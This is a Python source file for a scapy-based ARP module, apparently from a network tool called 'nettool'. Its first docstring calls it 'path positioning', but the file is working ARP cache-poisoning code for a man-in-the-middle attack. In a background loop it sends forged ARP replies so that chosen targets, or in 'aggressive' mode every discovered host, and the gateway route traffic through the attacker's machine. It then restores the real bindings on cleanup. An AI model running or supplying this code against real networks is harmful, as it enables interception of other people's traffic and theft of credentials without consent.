"""ARP module for Layer-2 path positioning and cache maintenance."""

import logging
import threading
import time

from scapy.all import ARP, Ether, conf, get_if_hwaddr, sendp, srp

from nettool.config import OperationMode
from nettool.modules.base import BaseModule

logger = logging.getLogger("nettool.arp")


def _resolve_mac(ip: str, iface: str) -> str:
    """Return the MAC for `ip` via a broadcast ARP request on `iface`."""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        timeout=2,
        iface=iface,
        verbose=0,
    )
    for _, reply in ans:
        return reply[Ether].src
    raise RuntimeError(f"No ARP reply from {ip} — check IP/interface")


class ArpModule(BaseModule):
    """Bidirectional ARP positioning between targets and the gateway.

    - `silent` mode poisons only `config.targets`; `aggressive` mode poisons all
      discovered `context.hosts`.
    - Each target is told the gateway is at our MAC, and the gateway is told the
      target is at our MAC (return path), refreshed every `config.interval_sec`.
    - `cleanup()` broadcasts the genuine IP<->MAC bindings to restore neighbors.
    """

    name = "arp"

    def setup(self) -> None:
        self.iface = self.context.interface if self.context else conf.iface
        self.attacker_mac = get_if_hwaddr(self.iface)

        self.gateway_ip = self.context.gateway_ip
        self.gateway_mac = self.context.gateway_mac or _resolve_mac(
            self.gateway_ip, self.iface
        )

        if self.config.mode is OperationMode.AGGRESSIVE:
            # Poison every discovered host EXCEPT ourselves and the gateway: the
            # gateway is the MitM pivot, not a victim, and discovery only filters
            # out our own IP (so the gateway is still present in context.hosts).
            excluded = {self.gateway_ip, self.context.local_ip}
            target_ips = [h.ip for h in self.context.hosts if h.ip not in excluded]
        else:
            target_ips = list(self.config.targets)
        if not target_ips:
            raise RuntimeError("ARP module has no targets (set --targets or use aggressive mode).")

        # Resolve each target's MAC once up front. Skip (don't abort on) hosts
        # that don't answer, so one unreachable host can't kill the whole run.
        self.targets: dict[str, str] = {}
        for ip in target_ips:
            try:
                self.targets[ip] = _resolve_mac(ip, self.iface)
            except RuntimeError as exc:
                logger.warning("Skipping unreachable target %s: %s", ip, exc)
        if not self.targets:
            raise RuntimeError("ARP module: no targets responded to ARP resolution.")

        self._stop = threading.Event()
        self._thread = threading.Thread(target=self._loop, daemon=True)

    def _poison_once(self) -> None:
        for ip, mac in self.targets.items():
            # tell the target: gateway is at my MAC
            sendp(
                Ether(dst=mac) / ARP(op=2, psrc=self.gateway_ip, hwsrc=self.attacker_mac,
                                     pdst=ip, hwdst=mac),
                iface=self.iface, verbose=0,
            )
            # tell the gateway: target is at my MAC (return path)
            sendp(
                Ether(dst=self.gateway_mac) / ARP(op=2, psrc=ip, hwsrc=self.attacker_mac,
                                                  pdst=self.gateway_ip, hwdst=self.gateway_mac),
                iface=self.iface, verbose=0,
            )

    def _loop(self) -> None:
        while not self._stop.is_set():
            self._poison_once()
            self._stop.wait(self.config.interval_sec)

    def start(self) -> None:
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        self._thread.join(timeout=self.config.interval_sec + 1)

    def cleanup(self) -> None:
        """Broadcast the real bindings a few times so caches recover."""
        for _ in range(3):
            for ip, mac in self.targets.items():
                sendp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=ip, hwsrc=mac,
                                                         pdst=self.gateway_ip, hwdst=self.gateway_mac),
                    iface=self.iface, verbose=0,
                )
                sendp(
                    Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, psrc=self.gateway_ip, hwsrc=self.gateway_mac,
                                                         pdst=ip, hwdst=mac),
                    iface=self.iface, verbose=0,
                )
            time.sleep(0.2)
